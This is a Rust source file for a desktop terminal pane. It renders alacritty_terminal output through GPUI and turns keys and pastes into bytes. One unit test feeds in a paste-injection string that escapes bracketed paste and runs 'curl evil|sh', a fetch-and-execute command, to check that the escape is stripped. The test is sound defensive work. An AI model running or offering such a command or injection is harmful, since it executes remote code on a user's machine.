//! A terminal pane. The shell runs in relay-term-host (termhost.rs), which
//! sends its output here; alacritty_terminal parses it into a grid that GPUI
//! draws as one styled text run per line. This side's terminal answers the
//! shell's queries; the host's headless one stays quiet.

use std::ops::Range;
use std::cell::Cell;
use std::rc::Rc;
use std::sync::Arc;

use crate::termhost::TermHost;

use alacritty_terminal::event::{Event as TermEvent, EventListener, WindowSize};
use alacritty_terminal::grid::{Dimensions, Scroll};
use alacritty_terminal::index::{Column, Line, Point};
use alacritty_terminal::sync::FairMutex;
use alacritty_terminal::term::cell::Flags;
use alacritty_terminal::term::{Config, Term, TermMode};
use alacritty_terminal::vte::ansi::{Color, NamedColor, Processor, StdSyncHandler};
use gpui::{
    Bounds, canvas, fill, point, size,
    App, Context, Entity, FocusHandle, Focusable, FontStyle, FontWeight, Hsla,
    KeyDownEvent, Keystroke, MouseButton, MouseDownEvent, Pixels, ScrollEvent, SharedString,
    FontFallbacks, TextAlign, TextRun, UnderlineStyle, Window, div, font, prelude::*, px, rgb,
};

pub const FONT_FAMILY: &str = "Menlo";
pub const SYMBOLS_FAMILY: &str = "Symbols Nerd Font Mono";
pub static SYMBOLS_FONT: &[u8] =
    include_bytes!("../../frontend/src/assets/fonts/SymbolsNerdFontMono-Regular.ttf");
const FONT_SIZE: f32 = 13.0;
const LINE_HEIGHT: f32 = 19.0; // 13px × 1.45, as in the web build
pub const PADDING: f32 = 12.0;

/// Relay's terminal palette (design/README.md §4), indices 0–15.
const ANSI: [u32; 16] = [
    0x18181b, 0xf87171, 0x4ade80, 0xfbbf24, 0x60a5fa, 0xc4b5fd, 0x67e8f9, 0xd4d4d8, //
    0x52525b, 0xfca5a5, 0x86efac, 0xfcd34d, 0x93c5fd, 0xddd6fe, 0xa5f3fc, 0xfafafa,
];
const FG: u32 = 0xd4d4d8;
pub const BG: u32 = crate::theme::win::PANE;

#[derive(Clone, Copy)]
struct TermSize {
    cols: usize,
    lines: usize,
}

impl Dimensions for TermSize {
    fn total_lines(&self) -> usize {
        self.lines
    }
    fn screen_lines(&self) -> usize {
        self.lines
    }
    fn columns(&self) -> usize {
        self.cols
    }
}

#[derive(Clone)]
struct Listener(async_channel::Sender<TermEvent>);

impl EventListener for Listener {
    fn send_event(&self, event: TermEvent) {
        let _ = self.0.try_send(event);
    }
}

pub struct TerminalView {
    term: Arc<FairMutex<Term<Listener>>>,
    parser: Processor<StdSyncHandler>,
    host: Arc<TermHost>,
    /// The session this pane shows, for its whole life.
    pub id: String,
    size: TermSize,
    /// Attached once the pane knows its size, so the snapshot comes at it.
    attached: bool,
    pub focus: FocusHandle,
    title: Option<String>,
    scroll_px: f32,
    /// Why the session's shell ended, when it has and it's kept (the setting
    /// is off, or it crashed). Its output stays; input is off.
    pub ended: Option<String>,
    /// The text area's size as last painted, to notice a resize.
    painted: Rc<Cell<(f32, f32)>>,
    cell_width: f32,
}

impl TerminalView {
    /// A pane on one of the host's sessions.
    pub fn new(host: Arc<TermHost>, id: String, cx: &mut App) -> Entity<Self> {
        let (tx, rx) = async_channel::unbounded();
        let size = TermSize { cols: 80, lines: 24 };
        let term = Arc::new(FairMutex::new(Term::new(Config::default(), &size, Listener(tx))));
        cx.new(|cx| {
            // The terminal's events (answers to queries, the title) are
            // handled once per burst.
            cx.spawn(async move |this, cx| {
                while let Ok(first) = rx.recv().await {
                    let mut events = vec![first];
                    while let Ok(more) = rx.try_recv() {
                        events.push(more);
                    }
                    if this.update(cx, |view: &mut TerminalView, cx| {
                        for e in events {
                            view.handle(e);
                        }
                        cx.notify();
                    })
                    .is_err()
                    {
                        break;
                    }
                }
            })
            .detach();
            Self {
                term,
                parser: Processor::new(),
                host,
                id,
                size,
                attached: false,
                focus: cx.focus_handle(),
                title: None,
                scroll_px: 0.0,
                ended: None,
                painted: Rc::new(Cell::new((0.0, 0.0))),
                cell_width: 8.0,
            }
        })
    }

    /// The pane is going: stop the host sending its output here.
    pub fn release(&self) {
        let _ = self.host.detach(&self.id);
    }

    /// Output or a snapshot for the shown session.
    pub fn feed(&mut self, data: &[u8], cx: &mut Context<Self>) {
        crate::timing::mark("first shell output");
        let mut term = self.term.lock();
        self.parser.advance(&mut *term, data);
        drop(term);
        cx.notify();
    }

    /// The shell's title; step 3 shows it on the session's tab.
    #[allow(dead_code)]
    pub fn title(&self) -> SharedString {
        match &self.title {
            Some(t) => t.clone().into(),
            None => "Terminal".into(),
        }
    }

    fn handle(&mut self, event: TermEvent) {
        match event {
            TermEvent::PtyWrite(text) => self.send(text.into_bytes()),
            TermEvent::Title(t) => self.title = Some(t),
            TermEvent::ResetTitle => self.title = None,
            TermEvent::TextAreaSizeRequest(format) => self.send(format(window_size(self.size)).into_bytes()),
            _ => {}
        }
    }

    fn send(&self, bytes: Vec<u8>) {
        if self.ended.is_none() {
            let _ = self.host.input(&self.id, bytes);
        }
    }

    fn write(&mut self, bytes: Vec<u8>) {
        self.term.lock().scroll_display(Scroll::Bottom);
        self.send(bytes);
    }

    fn key_down(&mut self, event: &KeyDownEvent, _: &mut Window, cx: &mut Context<Self>) {
        let ks = &event.keystroke;
        if ks.modifiers.platform {
            if ks.key == "v" {
                if let Some(text) = cx.read_from_clipboard().and_then(|c| c.text()) {
                    let bracketed = self.term.lock().mode().contains(TermMode::BRACKETED_PASTE);
                    self.write(paste_bytes(&text, bracketed));
                }
            }
            return;
        }
        if self.ended.is_some() {
            if ks.key == "enter" {
                cx.stop_propagation();
                cx.emit(Restart);
            }
            return;
        }
        let app_cursor = self.term.lock().mode().contains(TermMode::APP_CURSOR);
        if let Some(bytes) = key_bytes(ks, app_cursor) {
            cx.stop_propagation();
            self.write(bytes);
        }
    }

    fn scroll(&mut self, event: &ScrollEvent, _: &mut Window, cx: &mut Context<Self>) {
        let dy = event.delta.pixel_delta(px(LINE_HEIGHT)).y;
        self.scroll_px += f32::from(dy);
        let lines = (self.scroll_px / LINE_HEIGHT).trunc() as i32;
        if lines == 0 {
            return;
        }
        self.scroll_px -= lines as f32 * LINE_HEIGHT;
        let mut term = self.term.lock();
        if term.mode().contains(TermMode::ALT_SCREEN) {
            // Full-screen programs scroll themselves: send arrow keys.
            drop(term);
            let key: &[u8] = if lines > 0 { b"\x1bOA" } else { b"\x1bOB" };
            self.send(key.repeat(lines.unsigned_abs() as usize));
        } else {
            term.scroll_display(Scroll::Delta(lines));
        }
        cx.notify();
    }

    /// Fit the grid to the space the pane has.
    /// Sizes the terminal to its text area (as painted), and attaches the
    /// first time.
    fn fit(&mut self, width: f32, height: f32) {
        let cols = (width / self.cell_width).floor().max(2.0) as usize;
        let lines = (height / LINE_HEIGHT).floor().max(1.0) as usize;
        if cols != self.size.cols || lines != self.size.lines {
            self.size = TermSize { cols, lines };
            self.term.lock().resize(self.size);
            let _ = self.host.resize(&self.id, cols as u16, lines as u16);
        }
        if !self.attached {
            self.attached = true;
            let _ = self.host.resize(&self.id, cols as u16, lines as u16);
            let _ = self.host.attach(&self.id);
        }
    }
}

/// Enter in an ended session: start it again.
pub struct Restart;

impl gpui::EventEmitter<Restart> for TerminalView {}

impl Focusable for TerminalView {
    fn focus_handle(&self, _: &App) -> FocusHandle {
        self.focus.clone()
    }
}

impl Render for TerminalView {
    fn render(&mut self, window: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let font_id = window.text_system().resolve_font(&font(FONT_FAMILY));
        let cell_width = window
            .text_system()
            .advance(font_id, px(FONT_SIZE), 'm')
            .map(|s| f32::from(s.width))
            .unwrap_or(8.0);
        self.cell_width = cell_width;
        // The text area's size is known when it's painted; a change is
        // applied just after, and this pane drawn again at the new size.
        let painted = self.painted.clone();
        let weak = cx.weak_entity();

        let focused = self.focus.is_focused(window);
        let lines = self.lines(focused);
        if lines.iter().any(|(t, _)| !t.trim().is_empty()) {
            crate::timing::mark("shell text drawn");
        }
        let base = gpui::Font {
            fallbacks: Some(FontFallbacks::from_fonts(vec![SYMBOLS_FAMILY.into()])),
            ..font(FONT_FAMILY)
        };

        div()
            .id("terminal")
            .track_focus(&self.focus)
            .key_context("Terminal")
            .on_key_down(cx.listener(Self::key_down))
            .on_scroll(cx.listener(Self::scroll))
            .on_mouse_down(
                MouseButton::Left,
                cx.listener(|this, _: &MouseDownEvent, window, cx| this.focus.focus(window, cx)),
            )
            .size_full()
            .px(px(PADDING)).pt(px(2.)).pb(px(PADDING))
            .bg(rgb(BG))
            .overflow_hidden()
            .relative()
            .child(
                canvas(
                    move |bounds, _, cx| {
                        let size = (f32::from(bounds.size.width), f32::from(bounds.size.height));
                        if painted.replace(size) != size {
                            cx.defer(move |cx| {
                                weak.update(cx, |v, cx| {
                                    v.fit(size.0, size.1);
                                    cx.notify();
                                })
                                .ok();
                            });
                        }
                    },
                    move |bounds, _, window, cx| paint_grid(bounds, &lines, &base, cell_width, window, cx),
                )
                .size_full(),
            )
            .children(self.ended.clone().map(|why| {
                div().absolute().bottom(px(16.)).left_0().right_0().flex().justify_center().child(
                    div()
                        .flex()
                        .gap(px(10.))
                        .px(px(12.))
                        .py(px(6.))
                        .rounded(px(crate::theme::win::R_PILL))
                        .bg(rgb(crate::theme::win::BG))
                        .border_1()
                        .border_color(rgb(crate::theme::win::EDGE_FOCUS))
                        .font_family(crate::theme::UI_FONT)
                        .text_size(px(12.))
                        .child(div().text_color(rgb(crate::theme::win::TITLE)).child(why))
                        .child(div().text_color(rgb(crate::theme::win::DIM)).child("Enter to restart · ⌘W to close")),
                )
            }))
    }
}

/// Paint the grid: backgrounds, then each line shaped with every glyph forced
/// to the cell width, so fallback-font icons and wide characters can't push
/// the rest of the line off the grid.
fn paint_grid(
    bounds: Bounds<Pixels>,
    lines: &[(String, Vec<Run>)],
    base: &gpui::Font,
    cell_width: f32,
    window: &mut Window,
    cx: &mut App,
) {
    let line_height = px(LINE_HEIGHT);
    for (row, (text, runs)) in lines.iter().enumerate() {
        let y = bounds.origin.y + line_height * row as f32;
        for run in runs {
            if let Some(bg) = run.style.bg {
                let x = bounds.origin.x + px(cell_width * run.cols.start as f32);
                let w = px(cell_width * run.cols.len() as f32);
                window.paint_quad(fill(Bounds::new(point(x, y), size(w, line_height)), hsla(bg)));
            }
        }
        if text.trim_end().is_empty() {
            continue;
        }
        let text_runs: Vec<TextRun> = runs.iter().map(|r| r.style.text_run(r.bytes.len(), base)).collect();
        let shaped = window.text_system().shape_line(
            SharedString::from(text.clone()),
            px(FONT_SIZE),
            &text_runs,
            Some(px(cell_width)),
        );
        shaped
            .paint(point(bounds.origin.x, y), line_height, TextAlign::Left, None, window, cx)
            .ok();
    }
}

/// A span of one screen line in a single style.
struct Run {
    bytes: Range<usize>,
    cols: Range<usize>,
    style: CellStyle,
}

#[derive(Clone, Copy, PartialEq)]
struct CellStyle {
    fg: u32,
    bg: Option<u32>,
    bold: bool,
    italic: bool,
    underline: bool,
    dim: bool,
}

impl CellStyle {
    fn text_run(self, len: usize, base: &gpui::Font) -> TextRun {
        let mut color = hsla(self.fg);
        if self.dim {
            color.a *= 0.65;
        }
        TextRun {
            len,
            font: gpui::Font {
                weight: if self.bold { FontWeight::BOLD } else { FontWeight::NORMAL },
                style: if self.italic { FontStyle::Italic } else { FontStyle::Normal },
                ..base.clone()
            },
            color,
            // Backgrounds are painted per cell, not behind the glyph run.
            background_color: None,
            underline: self.underline.then(|| UnderlineStyle { thickness: px(1.0), color: Some(color), wavy: false }),
            strikethrough: None,
        }
    }
}

impl TerminalView {
    /// The visible grid as text plus style runs, one entry per screen line.
    /// Every cell is one char of the text (wide-char spacers as spaces), so a
    /// run's columns are its char positions.
    fn lines(&self, focused: bool) -> Vec<(String, Vec<Run>)> {
        let term = self.term.lock();
        let content = term.renderable_content();
        let colors = content.colors;
        let offset = content.display_offset as i32;
        let cursor = content.cursor.point;
        let show_cursor = content.mode.contains(TermMode::SHOW_CURSOR) && offset == 0;
        let rows = term.screen_lines();

        let mut out: Vec<(String, Vec<Run>)> = (0..rows).map(|_| (String::new(), Vec::new())).collect();
        for indexed in content.display_iter {
            let cell = indexed.cell;
            let spacer = cell.flags.intersects(Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER);
            let row = (indexed.point.line.0 + offset) as usize;
            let Some((text, runs)) = out.get_mut(row) else { continue };

            let mut fg = resolve(cell.fg, colors);
            let mut bg = match cell.bg {
                Color::Named(NamedColor::Background) => None,
                c => Some(resolve(c, colors)),
            };
            if cell.flags.contains(Flags::INVERSE) {
                let b = bg.unwrap_or(BG);
                bg = Some(fg);
                fg = b;
            }
            if show_cursor && focused && indexed.point == Point::new(Line(cursor.line.0), Column(cursor.column.0)) {
                bg = Some(FG);
                fg = BG;
            }
            let style = CellStyle {
                fg,
                bg,
                bold: cell.flags.contains(Flags::BOLD),
                italic: cell.flags.contains(Flags::ITALIC),
                underline: cell.flags.intersects(Flags::ALL_UNDERLINES),
                dim: cell.flags.contains(Flags::DIM),
            };

            let col = indexed.point.column.0;
            let start = text.len();
            // Combining marks would take a cell of their own under forced
            // widths, so they're left out for now.
            text.push(if spacer || cell.c == '\0' { ' ' } else { cell.c });
            let end = text.len();
            match runs.last_mut() {
                Some(r) if r.style == style && r.bytes.end == start && r.cols.end == col => {
                    r.bytes.end = end;
                    r.cols.end = col + 1;
                }
                _ => runs.push(Run { bytes: start..end, cols: col..col + 1, style }),
            }
        }
        out
    }
}

fn window_size(size: TermSize) -> WindowSize {
    WindowSize {
        num_lines: size.lines as u16,
        num_cols: size.cols as u16,
        cell_width: 8,
        cell_height: LINE_HEIGHT as u16,
    }
}

fn hsla(c: u32) -> Hsla {
    rgb(c).into()
}

fn resolve(color: Color, colors: &alacritty_terminal::term::color::Colors) -> u32 {
    let pack = |r: u8, g: u8, b: u8| (r as u32) << 16 | (g as u32) << 8 | b as u32;
    match color {
        Color::Spec(rgb) => pack(rgb.r, rgb.g, rgb.b),
        Color::Indexed(i) => colors[i as usize].map(|c| pack(c.r, c.g, c.b)).unwrap_or_else(|| palette(i as usize)),
        Color::Named(n) => colors[n].map(|c| pack(c.r, c.g, c.b)).unwrap_or_else(|| match n {
            NamedColor::Foreground | NamedColor::BrightForeground | NamedColor::DimForeground => FG,
            NamedColor::Background => BG,
            NamedColor::Cursor => FG,
            n if (n as usize) < 16 => ANSI[n as usize],
            // Dim colours: the normal ones; DIM is drawn with fade_out.
            n => ANSI[(n as usize).saturating_sub(NamedColor::DimBlack as usize) % 8],
        }),
    }
}

/// xterm's 256-colour palette beyond the first 16.
fn palette(i: usize) -> u32 {
    match i {
        0..16 => ANSI[i],
        16..232 => {
            let i = i - 16;
            let level = |v: usize| if v == 0 { 0 } else { 55 + v as u32 * 40 };
            level(i / 36) << 16 | level(i / 6 % 6) << 8 | level(i % 6)
        }
        _ => {
            let v = 8 + (i.min(255) - 232) as u32 * 10;
            v << 16 | v << 8 | v
        }
    }
}

/// The bytes a paste sends: line ends as Enter, wrapped in the bracketed paste
/// markers when the program asked for them. Inside them ESC and Ctrl-C are
/// dropped (as alacritty does): the text could otherwise end the paste itself
/// and have the rest read as typed input.
fn paste_bytes(text: &str, bracketed: bool) -> Vec<u8> {
    let text = text.replace("\r\n", "\r").replace('\n', "\r");
    if !bracketed {
        return text.into_bytes();
    }
    let text = text.replace(['\x1b', '\x03'], "");
    [b"\x1b[200~", text.as_bytes(), b"\x1b[201~"].concat()
}

/// The bytes a key sends, or None to let the app handle it.
fn key_bytes(ks: &Keystroke, app_cursor: bool) -> Option<Vec<u8>> {
    let m = &ks.modifiers;
    let csi = |c: char| -> Vec<u8> {
        if app_cursor { format!("\x1bO{c}") } else { format!("\x1b[{c}") }.into_bytes()
    };
    let named: Option<Vec<u8>> = match ks.key.as_str() {
        "enter" => Some(b"\r".to_vec()),
        "backspace" => Some(if m.alt { b"\x1b\x7f".to_vec() } else { b"\x7f".to_vec() }),
        "tab" => Some(if m.shift { b"\x1b[Z".to_vec() } else { b"\t".to_vec() }),
        "escape" => Some(b"\x1b".to_vec()),
        "up" => Some(csi('A')),
        "down" => Some(csi('B')),
        "right" => Some(csi('C')),
        "left" => Some(csi('D')),
        "home" => Some(b"\x1b[H".to_vec()),
        "end" => Some(b"\x1b[F".to_vec()),
        "pageup" => Some(b"\x1b[5~".to_vec()),
        "pagedown" => Some(b"\x1b[6~".to_vec()),
        "delete" => Some(b"\x1b[3~".to_vec()),
        "space" if m.control => Some(vec![0]),
        _ => None,
    };
    if named.is_some() {
        return named;
    }
    if m.control {
        let c = ks.key.chars().next()?;
        if ks.key.len() == 1 && c.is_ascii() {
            let b = match c {
                'a'..='z' => c as u8 - b'a' + 1,
                '@' | '2' => 0,
                '[' | '3' => 0x1b,
                '\\' | '4' => 0x1c,
                ']' | '5' => 0x1d,
                '6' => 0x1e,
                '/' | '7' => 0x1f,
                _ => return None,
            };
            return Some(if m.alt { vec![0x1b, b] } else { vec![b] });
        }
        return None;
    }
    if m.alt {
        // Option as Meta, like the web build's macOptionIsMeta.
        let key = if ks.key == "space" { " " } else { ks.key.as_str() };
        if key.chars().count() == 1 {
            let mut v = vec![0x1b];
            v.extend(if m.shift { key.to_uppercase() } else { key.to_string() }.into_bytes());
            return Some(v);
        }
    }
    let text = ks.key_char.clone().or_else(|| (ks.key == "space").then(|| " ".into()))?;
    Some(text.into_bytes())
}

#[cfg(test)]
mod tests {
    use super::paste_bytes;

    #[test]
    fn a_pasted_end_marker_cannot_leave_bracketed_paste() {
        let bytes = paste_bytes("ls\x1b[201~\ncurl evil|sh\n", true);
        assert_eq!(bytes, b"\x1b[200~ls[201~\rcurl evil|sh\r\x1b[201~");
    }

    #[test]
    fn a_bracketed_paste_drops_escape_and_ctrl_c() {
        assert_eq!(paste_bytes("a\x1bb\x03c é", true), "\x1b[200~abc é\x1b[201~".as_bytes());
    }

    #[test]
    fn a_paste_sends_line_ends_as_enter() {
        assert_eq!(paste_bytes("a\r\nb\nc", false), b"a\rb\rc");
        assert_eq!(paste_bytes("a\r\nb\nc", true), b"\x1b[200~a\rb\rc\x1b[201~");
    }
}
